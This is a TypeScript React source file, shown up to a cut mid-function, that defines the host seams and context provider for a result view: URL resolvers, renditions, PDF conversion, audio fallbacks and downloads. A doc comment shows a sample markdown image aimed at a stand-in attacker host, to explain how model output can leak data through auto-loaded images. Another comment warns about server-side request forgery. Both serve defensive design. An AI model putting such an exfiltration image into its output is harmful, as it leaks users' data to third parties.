'use client';

import { createContext, use, useCallback, useEffect, useMemo, useRef, type ReactNode } from 'react';
import type { ReadAbsenceReason } from '../core/absence';
import type { SaveFile, SaveFiles, SaveResult } from '../core/save-plan';
import type { LoadText } from '../core/stored-value';
import type { StuffFileKind } from '../core/stuff-files';
import { absoluteUrl } from './absolute-url';
import { resolveHtmlStorageUrls, type MarkupResolvers, type ResolveUrls } from './markup-storage';
import { saveInBrowser } from './save-in-browser';

export type { ResolveUrls } from './markup-storage';

/**
 * The host's seam for turning a stored reference into something a browser can
 * fetch.
 *
 * ## Why a result view needs one at all
 *
 * A run's files do not come back as public URLs. They come back as
 * `pipelex-storage://…` references, which are an identity in the runtime's
 * store and resolve nowhere in a browser. Without a way to exchange them, every
 * file arm in the result view degrades to naming the file — a PDF that cannot
 * be previewed, an image gallery of blank tiles — and no amount of care in
 * those arms can fix it, because the missing thing is a fact only the host has.
 *
 * ## Why it is SYNCHRONOUS
 *
 * The obvious shape is `(uri) => Promise<string | null>`, and it is the wrong
 * one here. It would put a loading state, a race and an effect into every arm
 * that paints a file — inside table cells and gallery tiles, which are the
 * places least able to carry them — and a gallery of twenty images would make
 * twenty independent round trips as it scrolled.
 *
 * A host that resolves by REWRITING (the common case: map the reference onto
 * its own `/assets` route, which checks ownership and streams the object) has
 * no round trip to make and is served exactly by a pure function. A host that
 * genuinely must presign is better off resolving the run's references in one
 * batch — it holds the payload before it renders it — and closing over the
 * result, which is also the only shape that does not make a gallery quadratic.
 *
 * So the seam is a pure function, and the async case is a lookup in a map the
 * host filled. That is a real constraint on a host and it is stated rather than
 * hidden.
 *
 * ## The contract
 *
 * Return `undefined` for a reference this host cannot resolve, and the view
 * falls back to naming the file — which is what it does with no resolver at
 * all. Never return a URL that will 404: a broken image tile says less than a
 * filename.
 */
export type ResolveUrl = (url: string) => string | undefined;

/**
 * What the view asks a host for when it draws a picture small: the width it
 * would like the picture to be, in the picture's own pixels.
 *
 * It is the width that covers the box the view draws the picture in, at twice
 * the box's CSS size, so the copy stays sharp on a high-density screen, and it
 * follows the picture's shape when the payload states its `width` and
 * `height`. A gallery's tile is a square narrower than 288 CSS pixels that
 * the picture covers: `576` for a square or portrait picture, and `576` times
 * the aspect ratio for a landscape one, which covers the square by its
 * height. A table cell's thumbnail is 40 CSS pixels tall at the picture's own
 * width: `80` times the aspect ratio, and never less than `256`. A picture of
 * no stated shape is asked for at `576` in a tile and `256` in a cell. The
 * view reads these from the shape rather than measuring each box, so a host
 * that makes its copies on demand keeps few per picture, and may round a
 * width up to the nearest copy it keeps.
 */
export interface RenditionRequest {
  width: number;
}

/**
 * The host's seam for a SMALLER copy of a picture, which the view draws where
 * it shows the picture small: a gallery's tiles and a table cell's thumbnail.
 *
 * ## Why a result view needs one
 *
 * Without it every tile loads the whole picture: a generated image is around
 * a megabyte at 1024 pixels, drawn in a box of 150. A gallery of six spins for
 * seconds before a single tile shows, and a table with a picture per row loads
 * every original to draw a thumbnail 40 pixels tall. The kernel cannot make a
 * smaller copy itself, since it holds a reference and the host holds the file;
 * a host that can (a resizing route, copies made when the file was stored, an
 * image service in front of its storage) answers here.
 *
 * ## The contract
 *
 * Called with the picture's own `url` member, exactly as `resolveUrl` is (a
 * `pipelex-storage://` reference, or whatever `http(s):` or `data:` URL the
 * payload carries), and the {@link RenditionRequest}. Answer the URL of a copy
 * of that picture at least `width` pixels wide (or the original's own width,
 * where the original is narrower), keeping its aspect ratio, or `undefined`
 * to have the view draw the whole picture, which is exactly what it does with
 * no such function. Synchronous and pure, for the reasons `ResolveUrl` gives:
 * a host that presigns its copies resolves them in a batch before it renders
 * and closes over the result.
 *
 * - **The answer passes the URL gate**, as any resolver's does, and an answer
 *   the gate refuses counts as none.
 * - **It only ever paints.** The copy is the `src` of that one small picture
 *   and nothing else: the viewer the picture opens, its "open the original"
 *   link, its copy control and every download keep the whole picture's URL,
 *   chosen as before (`resolveUrl`, then `public_url`, then `url`). A copy
 *   therefore never becomes the file a reader opens, saves or shares, and is
 *   never framed.
 * - **It is asked only about a picture the view can already paint.** A copy
 *   makes a picture lighter; it never makes one showable that is not, so a
 *   stored reference neither `resolveUrl` nor the payload can paint is still
 *   named rather than drawn.
 * - **A copy that does not load gives way to the whole picture**, so a
 *   missing copy costs the reader the wait, never the picture.
 */
export type ResolveRendition = (url: string, request: RenditionRequest) => string | undefined;

/**
 * What the payload declares about a document a host is asked for a PDF of, so
 * that a host can decide by the document's format.
 */
export interface DocumentPdfRequest {
  filename?: string;
  mimeType?: string;
}

/**
 * Where the PDF of a document stands, in the host's answer.
 *
 * - `ready`: `url` is where the PDF is read. It passes the same gate as any
 *   resolver's answer, and the same frame rule: a root-relative path, or an
 *   absolute `http(s):` URL on the page's own origin, is framed. An answer the
 *   frame rule refuses (another origin, such as a presigned storage URL) is
 *   drawn page by page from the host's `loadBytes`, asked with this `url`, when
 *   the host supplies it and a `pdfWorker` (see {@link LoadBytes}); with
 *   either missing, or for an answer the gate refuses, it reads as
 *   `unavailable`.
 * - `preparing`: the host is making the PDF. The view says so and asks again.
 * - `failed`: the host could not make the PDF. `message`, when the host can
 *   say why (a file protected by a password), is shown to the reader as it
 *   stands, so it must be in the reader's language; with none, the view says
 *   the package's `documentPdfFailed`. The reader is offered to try again,
 *   unless `final` is `true`: the host knows asking again cannot help this file
 *   (it cannot be opened at all), and the view shows the message alone.
 * - `unavailable`: there is no PDF of this document to be had, and asking
 *   again would not change that (a file past the host's limits). The view says
 *   there is no preview.
 */
export type DocumentPdfAnswer =
  | { state: 'ready'; url: string }
  | { state: 'preparing' }
  | { state: 'failed'; message?: string; final?: boolean }
  | { state: 'unavailable' };

/**
 * One question to the host about one document: where does its PDF stand?
 *
 * The view asks while the preview is open, and again while the answer is
 * `preparing`, so asking twice must not start the work twice. Every preview
 * starts open, in `app` and in `studio` alike, so the ask comes as the
 * document mounts, with no click; a reader who folds the preview away stops
 * the asking, and unfolding it asks again. An ask that
 * throws, rejects, answers something else or takes longer than thirty seconds
 * reads as `failed`.
 */
export type AskDocumentPdf = () => Promise<DocumentPdfAnswer>;

/**
 * The host's seam for a PDF of a document the browser cannot render itself,
 * such as a Word, Excel or PowerPoint file.
 *
 * ## Why a result view needs one
 *
 * A browser renders a PDF and a picture and nothing else a run hands back, so
 * a `.docx` result is a name and a download. The kernel cannot convert it,
 * since it holds a reference and the host holds the file; a host that can make
 * a PDF of the file (a conversion service behind its storage) answers here.
 *
 * ## Why deciding and asking are apart
 *
 * Deciding is this function, which answers synchronously and is pure, as
 * `ResolveRendition` is. It is called while the view renders, for every
 * document the browser cannot render, and says only whether this host has a
 * way to a PDF of this document: `undefined` means it has none, and the view
 * behaves exactly as it does with no such function, offering no preview. So
 * the Preview toggle is decided with no round trip, and a server render and
 * the first browser render agree.
 *
 * Asking is the {@link AskDocumentPdf} it returns, which is the round
 * trip. It is asked only while the preview is open. Every preview starts open,
 * in every presentation, since a reader opening a result came to see what is
 * in it, so every document this function answers for is asked about as the
 * view mounts: a host that converts on first request converts every document
 * a result shows, and should expect one ask per such document. A preview the
 * reader folds away stops asking.
 *
 * ## The contract
 *
 * Called with the document's own `url` member, exactly as `resolveUrl` is, and
 * what the payload declares about it. The view decides which documents to ask
 * about only from whether the browser renders them, so a host answers for the
 * formats it converts, and the kernel keeps no list of them.
 *
 * - **A first view does not wait.** The ask is expected to answer quickly,
 *   `preparing` while the PDF is being made, and the view shows that it is
 *   preparing and asks again, at growing intervals, until the answer changes.
 *   It stops after three minutes and reads that as `failed`, and it stops when
 *   the reader folds the preview away.
 * - **It only ever shows pages.** The PDF is framed, drawn from its bytes, or
 *   linked from the card shown where the browser has no PDF viewer, and it is
 *   nothing else: the document's name, its copy control and every download
 *   keep the original.
 */
export type ResolveDocumentPdf = (
  url: string,
  request: DocumentPdfRequest,
) => AskDocumentPdf | undefined;

/**
 * What the payload declares about a recording a host is asked for another
 * source of.
 */
export interface AudioCopyRequest {
  filename?: string;
  mimeType?: string;
}

/**
 * Where another source of a recording stands, in the host's answer: the states
 * of a {@link DocumentPdfAnswer}, for a recording.
 *
 * - `ready`: `url` is where the copy is played. It passes the gate the player
 *   applies to every address (`AudioPlayer`'s `src`) and must answer range
 *   requests as that address does. A copy the browser refuses too sends the
 *   player back to the host (see {@link AudioCopyAsk}). An answer the gate
 *   refuses, and one whose `url` the browser already refused, read as
 *   `unavailable`.
 * - `preparing`: the host is making the copy. The player says so and asks again.
 * - `failed`: the host could not make the copy. `message`, when the host can
 *   say why, is shown to the reader as it stands, so it must be in the reader's
 *   language; with none, the player says the package's `audioCopyFailed`. The
 *   reader is offered to try again, unless `final` is `true`.
 * - `unavailable`: the host has no other source, or no more of them. The player
 *   says the browser cannot play the recording, and asks no more.
 */
export type AudioCopyAnswer =
  | { state: 'ready'; url: string }
  | { state: 'preparing' }
  | { state: 'failed'; message?: string; final?: boolean }
  | { state: 'unavailable' };

/** What the player tells the host each time it asks for another source. */
export interface AudioCopyAsk {
  /**
   * The `url` of each copy the host answered for this recording that the
   * browser refused, oldest first, as the host wrote it. Empty on the first
   * question, when the browser refused only the recording itself. A host with a
   * second format answers it once this holds one, and `unavailable` once it has
   * nothing more. A host whose links are signed afresh on each answer reads its
   * length rather than its content.
   */
  refused: readonly string[];
}

/**
 * One question to the host about one recording the browser refused: where does
 * another source stand?
 *
 * It is asked only once the browser has refused the recording, and again while
 * the answer is `preparing`, so asking twice must not start the work twice. An
 * ask that throws, rejects, answers something else or takes longer than thirty
 * seconds reads as `failed`.
 */
export type AskAudioCopy = (ask: AudioCopyAsk) => Promise<AudioCopyAnswer>;

/**
 * The host's seam for another source of a recording the browser cannot play,
 * such as an MP3 of an `.amr` voice memo: {@link ResolveDocumentPdf}, for a
 * recording.
 *
 * Deciding and asking are apart for the same reasons. This function is called
 * while the view renders, for every recording a result draws a player for and
 * the one behind a transcript, so it is synchronous and pure, and says only
 * whether the host has a way to another source: with `undefined`, or with no
 * such function, the recording loses its player once the browser refuses it.
 * Asking is the {@link AskAudioCopy} it returns. Unlike a document's, it is
 * asked only once the browser has refused the recording: what a browser plays
 * is the browser's to say, so the view keeps no list of formats, and a
 * recording that plays asks nothing.
 *
 * Called with the recording's own `url` member, or a
 * {@link TranscriptRecording}'s `src`, exactly as `resolveUrl` is, and what is
 * known of it. The copy only ever plays: the recording's name, its link, its
 * copy control and every download keep the original.
 *
 * An audio input never asks, whatever the host offers: a recording the browser
 * cannot play shows its line alone before the run.
 */
export type ResolveAudioCopy = (url: string, request: AudioCopyRequest) => AskAudioCopy | undefined;

/**
 * What the view tells the host when it asks for a document's bytes.
 */
export interface BytesRequest {
  /**
   * The ceiling the view draws under (`PDF_PAGES_MAX_BYTES`): a document larger
   * than this keeps its link whatever the host answers, so a host that can tell
   * the size before it downloads (a `Content-Length`, a size it stored) may
   * reject at once rather than fetch bytes the view will not draw.
   */
  maxBytes: number;
  /**
   * Aborted when the view no longer wants the bytes: the reader folded the
   * preview away or the document left the page. A host passes it to its
   * `fetch` (`fetch(url, { signal })`), so a download nobody will see stops
   * rather than running to its end. The view sets no deadline on the download
   * itself; see {@link LoadBytes}.
   */
  signal: AbortSignal;
}

/**
 * The host's seam for a stored document's BYTES, which the view hands to the
 * PDF renderer when it cannot frame the document.
 *
 * ## Why a result view needs one
 *
 * The view frames a document only when the host's resolver answered it on the
 * page's own origin (`frameableUrl`). A host whose view runs in a chat host's
 * sandboxed frame has no route on that origin: its documents are presigned
 * links on a storage bucket's host, which the frame rule refuses, so every PDF
 * was shown as its name and a link. With this seam the view draws the pages
 * itself, from bytes, onto canvases, and frames nothing: the method chooses the
 * bytes, never a page.
 *
 * ## The contract
 *
 * Called with the document's own `url` member, exactly as `resolveRendition`
 * and `resolveDocumentPdf` are, and the {@link BytesRequest}; and, for a
 * Word, Excel or PowerPoint file, with the `url` of the host's own `ready`
 * answer to `resolveDocumentPdf` when the frame rule refuses it, as it stands
 * in the answer, so the PDF the host made is drawn the same way. Resolve to the
 * file's bytes, as a `Uint8Array` or an `ArrayBuffer`. It is asked once the
 * open preview's frame-sized placeholder comes within a viewport's height of
 * the visible part of the page (at once where the browser has no
 * `IntersectionObserver`), so a result holding many PDFs asks only for those a
 * reader comes near, and the document keeps its link whatever happens:
 *
 * - **A failure that may pass** (a rejection or a throw, such as a failed
 *   fetch; or pdf.js not having parsed the document a minute after the bytes
 *   arrived) folds the preview away and keeps its toggle, and the seam is
 *   asked again when the reader unfolds it.
 * - **An answer the view will not draw** (anything but bytes, which is also
 *   reported with `console.error`; no bytes; more than `maxBytes`; a file
 *   pdf.js cannot parse, or an encrypted one) is final: the toggle goes, and
 *   the view does not ask again while the document stays mounted.
 *
 * ## The URL is the method's
 *
 * `url` is the payload's, and the method chose it: it may be the host's own
 * stored reference, or any URL at all. Read only references the host stores
 * itself (its own storage's links, resolved as `resolveUrl` resolves them) and
 * reject everything else. Never fetch an arbitrary URL with the reader's
 * credentials or the host's, and never through the host's own server, which
 * would hand a method a request from inside the host's network (server-side
 * request forgery). A `ready` answer's `url` is the host's own, so the same
 * guard admits it when it is a link to the host's own storage, and the seam
 * needs no second rule for it.
 *
 * ## The download's deadline is the host's
 *
 * Pass `request.signal` to the download: it is aborted when the reader folds
 * the preview away or the document leaves, so a download nobody will see does
 * not run to its end. The view itself sets no deadline on the download, since
 * only the host can tell a large file arriving slowly from a connection that
 * stalled, and a deadline on the whole download would fail the same file on
 * the same slow link at every retry. Bound it by inactivity (abort when no
 * data has arrived for a while) and reject, which folds the preview with its
 * toggle kept.
 *
 * The view copies what it is handed before pdf.js takes it (pdf.js transfers the
 * buffer to its worker, which empties the caller's copy), so a host may cache
 * and answer the same array again.
 *
 * Optional, and only useful together with `pdfWorker`. See `docs/result-view.md`,
 * "A PDF the view draws itself".
 */
export type LoadBytes = (url: string, request: BytesRequest) => Promise<Uint8Array | ArrayBuffer>;

/** The pdf.js worker, as a script URL or as a worker the host already started. */
export type PdfWorkerSource =
  | {
      /**
       * The URL of pdf.js's worker module (`pdf.worker.min.mjs`). The renderer
       * starts one worker from it per document drawn and stops it when the
       * document leaves, and wraps a cross-origin URL in a `blob:` module that
       * imports it, as pdf.js itself does, so it may be on another origin,
       * served with `Access-Control-Allow-Origin`.
       */
      workerSrc: string;
      workerPort?: undefined;
    }
  | {
      /**
       * A worker running pdf.js's worker module, started by the host, which
       * stays the host's: the renderer talks to it through pdf.js and never
       * terminates it.
       */
      workerPort: Worker;
      workerSrc?: undefined;
    };

/**
 * How the PDF renderer starts pdf.js's worker, and where it reads pdf.js's
 * optional data files. Supplied by the host, because this package does not
 * ship the worker: it is about 1.3 MB, every consumer would copy it, and it
 * must match the pdf.js the renderer runs exactly.
 *
 * Without one the renderer is off, and a PDF the view cannot frame keeps its
 * link. The data files are optional; what a host loses without each is in
 * `docs/result-view.md`.
 */
export type PdfWorkerConfig = PdfWorkerSource & {
  /**
   * The pdf.js version the worker was built from, typically `version` imported
   * from the same `pdfjs-dist` the worker's URL came from. When stated and
   * different from the pdf.js the renderer runs, the renderer reports it with
   * `console.error` and the document keeps its link, rather than pdf.js failing
   * later with a message nobody sees.
   */
  version?: string;
  /** Where pdf.js's packed CMaps are (`pdfjs-dist/cmaps/`), with a trailing slash. */
  cMapUrl?: string;
  /** Where pdf.js's standard fonts are (`pdfjs-dist/standard_fonts/`), with a trailing slash. */
  standardFontDataUrl?: string;
  /** Where pdf.js's WebAssembly decoders are (`pdfjs-dist/wasm/`), with a trailing slash. */
  wasmUrl?: string;
  /** Where pdf.js's ICC profiles are (`pdfjs-dist/iccs/`), with a trailing slash. */
  iccUrl?: string;
};

/**
 * How the host opens a link to another page, for a view whose own frame cannot
 * (a chat host's sandboxed frame, where a new tab is the host's to open). Called
 * with an `http:`, `https:` or `mailto:` URL the reader clicked. Optional;
 * unset, such a link opens in a new tab with `noopener noreferrer`. Today the
 * links inside a PDF the view draws itself go through it.
 */
export type OpenExternal = (url: string) => void;

/**
 * How a stored reference becomes a URL that works OUTSIDE this page — pasted
 * into another tab, another app, a colleague's message.
 *
 * Separate from `resolveUrl`, because the two answer different questions and a
 * host's answers genuinely differ. A display URL may be a path on the host's
 * own origin behind its session (`/api/assets/…`), which is what lets a strict
 * `img-src 'self'` policy stand and what keeps a picture from expiring while
 * the tab is open. That URL is useless on the clipboard: whoever pastes it has
 * no session. A share URL therefore carries its own credential — a freshly
 * minted presigned URL — and is minted per click rather than held, because it
 * starts expiring the moment it exists.
 *
 * Async for the same reason: minting one is a round trip. Omit it and the copy
 * control falls back to the display URL, which is right for a host whose
 * storage is public anyway.
 */
export type ResolveShareUrl = (url: string) => Promise<string | undefined>;

/**
 * What a `prose` value's markdown images do — and the default is not to load
 * them.
 *
 * A prose value is MODEL OUTPUT, and `![](https://attacker/collect?…)` in it is
 * a request the browser makes the moment the result is painted, before anyone
 * has read a word. Nothing was clicked and nothing was consented to, so the
 * exfiltration channel is open by default in a view whose whole content is
 * untrusted. `'link'` closes it: the image renders as a link carrying its alt
 * text, so nothing the model wrote is lost and the fetch waits for a click.
 *
 * `'load'` is the opt-in, for a host that knows where its prose images come
 * from — a method that composes a report out of its own stored figures, say.
 * Only `http:` and `https:` are ever painted or linked either way.
 */
export type ProseImages = 'link' | 'load';

/**
 * The recording a transcript was made from, as the host knows it: what the
 * transcript view plays beside the text.
 *
 * A `native.Transcript` does not hold its recording, so the view cannot find
 * it in the result: the host takes it from the run's inputs or from the result
 * of an earlier step, and hands it over here.
 */
export interface TranscriptRecording {
  /**
   * The recording's address. A stored reference is asked of `resolveUrl`
   * first, as every painted address is, and the answer passes the URL gate the
   * player applies (`AudioPlayer`'s `src`): it must answer range requests for
   * the player to seek.
   */
  src: string;
  /** The recording's file name, which heads the transcript and names its downloads. */
  name?: string;
  /** The recording's length in seconds, the server's measure, when the host has it. */
  durationSeconds?: number;
}

/**
 * The host's seam for the recording behind a transcript in a result: called
 * with the transcript's place in the result, one segment per record field or
 * list index from the root node's name (`['output']` for a result that is one
 * transcript, `['minutes', 'transcript']` for one inside a structure), and
 * answering its recording, or `undefined` when the host has none, in which
 * case the transcript is drawn with no player. A host with one recording and
 * one transcript answers it whatever the place; a method with several
 * recordings must say which transcript belongs to which. Synchronous and pure,
 * for the reasons `ResolveUrl` gives.
 */
export type TranscriptRecordingFor = (path: readonly string[]) => TranscriptRecording | undefined;

/**
 * What a result view's per-file download controls are set for: one of the
 * result's own files, or a transcript's text and subtitles.
 */
export type DownloadFileKind = StuffFileKind | 'transcript';

/**
 * Which download controls a result view draws, each set on its own.
 *
 * Apps want different things here: one shows only the download of the whole
 * result, another only a download on each image, a third both, a fourth
 * neither because it saves results its own way. So the two are independent,
 * and the per-file one can be narrowed to the kinds of file that should carry
 * it.
 *
 * Set once on `ResultEnvProvider`, because a file's own button is drawn deep
 * inside the result (a gallery tile, a table row's detail, a nested record) and
 * has to follow the setting whether or not a `StuffViewer` wraps it.
 * `StuffViewer`'s own `downloads` prop overrides it, key by key, for that one
 * panel.
 *
 * Hiding a control never disables saving: a host with its own save UI still
 * plans with `planStuffSave` and delivers through its own function.
 */
export interface DownloadDisplay {
  /** The header control that saves the whole result. Drawn unless `false`. */
  result?: boolean;
  /**
   * Each file's own download button: on every file when `true` (the default),
   * on none when `false`, or only on the kinds listed — `'image'`,
   * `'document'`, `'audio'`, `'markup'` for an HTML page, and `'transcript'`
   * for a transcript's text and subtitles.
   */
  files?: boolean | readonly DownloadFileKind[];
  /**
   * The "Download PDF" control on each HTML page, which makes a PDF of the
   * page in the browser and saves it. Drawn unless `false`.
   */
  pdf?: boolean;
  /**
   * Ask the reader for the file's name before each download, in a dialog
   * pre-filled with the name the plan chose. Off unless `true`.
   *
   * It is a behaviour of every download control rather than a control of its
   * own, which is why it sits beside the three that say which are drawn: the
   * PDF, the page's HTML, a file's own button, and the whole-result download.
   * A whole-result download saving one file asks for that file's name; one
   * saving several asks for the name they share, the base name, which names
   * the JSON copy and every file the payload did not name itself.
   */
  askFileName?: boolean;
}

/**
 * What a table of records does when its container is narrower than its
 * columns.
 *
 * `'scroll'`, the default, keeps every column a column and lets the table
 * scroll sideways, which suits a builder's panel where the columns are worth
 * comparing. `'stack'` is for a reader on a phone, where nothing should scroll
 * sideways: a table of up to three columns stays a table and wraps; one of four
 * to six becomes, while its own box is narrower than 640px, one block of label
 * and value pairs per row; one of more than six does so at every width. The
 * count is the columns the table shows, after `tableColumns`, and the width is
 * the table's own, read by a container query rather than off the viewport, so
 * a result panel beside a sidebar stacks on a wide screen too. See
 * `docs/result-view.md`.
 */
export type TableLayout = 'scroll' | 'stack';

/** An HTML page handed to a host's own PDF maker. */
export interface PdfPage {
  /**
   * The page as one standalone document: the frame document the preview shows,
   * under the same policy (no scripts, the same `img-src` and `font-src`), with
   * the stored pictures it names already resolved. A host that prints it
   * elsewhere, on a server, can fetch only what those resolvers answered as a
   * real URL or inline data: a `blob:` URL belongs to the reader's tab.
   */
  html: string;
  /** The PDF's document title, when the reader's file name gives one. */
  title?: string;
}

/**
 * How a host makes the PDF of an HTML page itself, typically on a server with
 * a print engine, which keeps the text as text: selectable, searchable and
 * editable. Resolve to the PDF's bytes; reject and the control shows its
 * failure. Unset, the PDF is made in the browser (`renderHtmlPdf`), whose pages
 * are pictures.
 */
export type RenderPdf = (page: PdfPage) => Promise<Blob>;

interface ResultEnv {
  resolveUrl?: ResolveUrl;
  /**
   * Reads a stored text: a `Text`, `Markdown`, `Html` or `JSON` value a run
   * kept in its storage rather than in the payload, which arrives as
   * `{url, size, mime_type, preview}`. Called with that `url`; resolve to the
   * text as stored, reject when it cannot be read.
   *
   * Asynchronous, unlike `resolveUrl`, because a text is read rather than
   * painted: nothing in the page can be handed a URL in its place, so the
   * host fetches the bytes through whatever authorises its storage. The view
   * shows the reference's `preview` with the value's size until it resolves,
   * then the value; a rejection shows the reference's description, never an
   * error that takes the view down. Each url is asked once per provider, and
   * only for a value the view shows, or a download saves.
   *
   * It need not be stable: an inline function is fine. The provider keeps one
   * cache for as long as it has a loader, and asks through the newest one.
   *
   * Optional. Unset, a stored value shows its `preview` and size, and a
   * download saves its reference. See {@link LoadText} and
   * `docs/stored-values.md`.
   */
  loadText?: LoadText;
  /**
   * Every stored reference an HTML page's pictures name, resolved in one call.
   *
   * A `native.Html` page embeds the pictures its method produced as
   * `pipelex-storage://` references (`<img src>`, `srcset`, a CSS `url()`),
   * which the frame cannot load. Before the page is shown, made into a PDF or
   * downloaded as HTML, the view collects the distinct references it holds and
   * hands them here, once, and writes each URL this answers into the page.
   *
   * Async and BULK, unlike `resolveUrl`, because a page is the one place every
   * reference is known at once, and a host that presigns can mint them all in
   * one round trip. Answer a `Map` or a plain record from reference to URL;
   * leave a reference out, or answer `null`, for one this host cannot resolve.
   * Each answer passes the URL gate like any resolver's.
   *
   * Optional. Unset, or for a reference it leaves out, each reference is asked
   * of `resolveUrl`; neither answering leaves that picture broken and the page
   * shown. A call that rejects or takes longer than ten seconds is read as no
   * answer, so a page is never held back by it for good.
   */
  resolveUrls?: ResolveUrls;
  /**
   * A smaller copy of a picture, for the places the view draws one small: a
   * gallery's tiles and a table cell's thumbnail. Optional; unset, or for a
   * picture it does not answer, the whole picture is drawn. See
   * {@link ResolveRendition}.
   */
  resolveRendition?: ResolveRendition;
  /**
   * A PDF of a document the browser cannot render, such as a Word file, which
   * the view shows in that document's preview. Optional; unset, or for a
   * document it does not answer, the document offers no preview. See
   * {@link ResolveDocumentPdf}.
   */
  resolveDocumentPdf?: ResolveDocumentPdf;
  /**
   * Another source of a recording the browser refused to play, such as an MP3
   * of an `.amr` voice memo, which the player then plays. Optional; unset, or
   * for a recording it does not answer, the recording loses its player. See
   * {@link ResolveAudioCopy}.
   */
  resolveAudioCopy?: ResolveAudioCopy;
  /**
   * A stored document's bytes, from which the view draws a PDF it cannot frame.
   * Optional; it takes effect only with `pdfWorker`. See {@link LoadBytes}.
   */
  loadBytes?: LoadBytes;
  /**
   * The pdf.js worker the PDF renderer runs, and pdf.js's optional data files.
   * Optional; unset, the renderer is off. See {@link PdfWorkerConfig}.
   */
  pdfWorker?: PdfWorkerConfig;
  /** How the host opens a link to another page. See {@link OpenExternal}. */
  openExternal?: OpenExternal;
  resolveShareUrl?: ResolveShareUrl;
  proseImages?: ProseImages;
  /**
   * How saved files reach the reader. Every download goes through it: the
   * whole-result control and each file's own button alike, each handing it the
   * files to save as a plan (a name, a media type, and the URL the gate
   * admitted or the inline text).
   *
   * Unset, files are saved by the browser tab (`saveInBrowser`), which fetches
   * each URL and saves the bytes through an object URL and a clicked link. A
   * host whose view runs in a sandboxed frame is refused all of that, and
   * supplies a function that asks the host to deliver the files instead —
   * passing the URLs on as links, since a host's download bridge fetches links
   * itself.
   *
   * It reports the files it could not deliver rather than throwing, so the
   * control can tell the reader which ones did not arrive.
   */
  saveFiles?: SaveFiles;
  /** Which download controls are drawn. Both, on every kind of file, when unset. */
  downloads?: DownloadDisplay;
  /**
   * How many data columns a table of records shows. Five when unset.
   *
   * A record with more fields than this keeps the columns a reader decides on —
   * its name first, then the values that fit a cell whole — and the rest move
   * into the row's detail, one click away. The columns shown keep the order the
   * method's author wrote them in. A record within the budget shows every field.
   *
   * It is a COUNT rather than a width the view measures, and that is the point:
   * a count renders the same table on a server, in a test and in a browser,
   * where a measured budget would change the table's shape after hydration, and
   * differently from one host to the next. A host that knows its panel is wide
   * raises it; `Infinity` shows every column. A value below one reads as one,
   * which is the record's name alone.
   */
  tableColumns?: number;
  /**
   * What a table of records does in a container narrower than its columns:
   * scroll sideways (`'scroll'`, the default) or stack its rows (`'stack'`).
   * See {@link TableLayout}.
   */
  tableLayout?: TableLayout;
  /**
   * The host's own PDF maker, which "Download PDF" calls instead of making the
   * PDF in the browser. See {@link RenderPdf}.
   */
  renderPdf?: RenderPdf;
  /**
   * Whether the host draws the result inside a panel of its own. Its tables
   * then draw no box of their own, keeping their header band and their row
   * rules: a table's rounded hairline inside the host's panel read as a box
   * in a box, under every app style. Unset, every table keeps its box, as on
   * a bare page, where the box is what says where the table ends. Only the
   * host knows whether a panel surrounds the result.
   */
  framed?: boolean;
  /**
   * The recording behind each transcript in the result, which its view plays
   * beside the text. Optional; unset, or for a transcript it does not answer,
   * the transcript is drawn with no player. See {@link TranscriptRecordingFor}.
   */
  transcriptRecording?: TranscriptRecordingFor;
  /**
   * What the person in front of the result may read of the reason a result is
   * missing: the reason, a part of it, or `undefined` to leave it out and show
   * what happened alone. Asked with the reason the run wrote and the absence's
   * kind. Unset, every reason is shown, which is right for whoever builds the
   * method; a host that also shows results to people who only run it answers
   * here for them, by the rule it already reads a failed run with.
   */
  readAbsenceReason?: ReadAbsenceReason;
}

const ResultEnvContext = createContext<ResultEnv>({});

export function ResultEnvProvider({
  resolveUrl,
  loadText,
  resolveUrls,
  resolveRendition,
  resolveDocumentPdf,
  resolveAudioCopy,
  loadBytes,
  pdfWorker,
  openExternal,
  resolveShareUrl,
  proseImages,
  tableColumns,
  tableLayout,
  saveFiles,
  downloads,
  renderPdf,
  framed,
  transcriptRecording,
  readAbsenceReason,
  children,
}: ResultEnv & { children: ReactNode }) {
  // One cache per provider, so a value shown twice (a panel and a download, a
  // delegated subtree) is read once. Kept whatever the loader's identity: a
  // host passing an inline function hands a new one on every render, and a
  // cache keyed on it was emptied each time, so every stored text in view was
  // fetched again. The cache asks through the newest loader the host gave.
  const loadRef = useRef(loadText);
  useEffect(() => {
    loadRef.current = loadText;
  });
  const hasLoader = loadText !== undefined;
  const cachedLoadText = useMemo(
    () =>
      hasLoader
        ? onceEach((url) => {
            const load = loadRef.current;
            return load ? load(url) : Promise.reject(new Error('The host gave no loader'));
          })
        : undefined,
    [hasLoader],
  );
  const env = useMemo(
    () => ({
      resolveUrl,
      loadText: cachedLoadText,
      resolveUrls,
      resolveRendition,
      resolveDocumentPdf,
      resolveAudioCopy,
      loadBytes,
      pdfWorker,
      openExternal,
      resolveShareUrl,
      proseImages,
      tableColumns,
      tableLayout,
      saveFiles,
      downloads,
      renderPdf,
      framed,
      transcriptRecording,
      readAbsenceReason,
    }),
    [
      resolveUrl,
      cachedLoadText,
      resolveUrls,
      resolveRendition,
      resolveDocumentPdf,
      resolveAudioCopy,
      loadBytes,
      pdfWorker,
      openExternal,
      resolveShareUrl,
      proseImages,
      tableColumns,
      tableLayout,
      saveFiles,
      downloads,
      renderPdf,
      framed,
      transcriptRecording,
      readAbsenceReason,
    ],
  );
  return <ResultEnvContext value={env}>{children}</ResultEnvContext>;
}

/**
 * The loader, asking each url once: a second ask while the first is in flight
 * or after it succeeded shares its answer. A failure is forgotten, so a view
 * mounted later asks again, rather than repeating a failure that may have been
 * a moment's.
 */
function onceEach(load: LoadText): LoadText {
  const asked = new Map<string, Promise<string>>();
  return (url) => {
    const known = asked.get(url);
    if (known) return known;
    const pending = Promise.resolve()
      .then(() => load(url))
      .then((text) => {
        if (typeof text !== 'string') throw new Error('The loader answered no text');
        return text;
      });
    asked.set(url, pending);
    pending.catch(() => {
      if (asked.get(url) === pending) asked.delete(url);
    });
    return pending;
  };
}

/**
 * The provider's settings with one panel's own laid over them, for everything
 * beneath: its download display key by key, its table layout and whether a
 * host's panel frames it. Internal: it is how `StuffViewer`'s `downloads`,
 * `tableLayout` and `framed` props reach the file buttons and the tables
 * drawn deep inside its tree.
 */
export function PanelEnvOverride({
  downloads,
  tableLayout,
  framed,
  children,
}: {
  downloads: DownloadDisplay | undefined;
  tableLayout: TableLayout | undefined;
  framed: boolean | undefined;
  children: ReactNode;
}) {
  const env = use(ResultEnvContext);
  const result = downloads?.result;
  const files = downloads?.files;
  const pdf = downloads?.pdf;
  const askFileName = downloads?.askFileName;
  const merged = useMemo(() => {
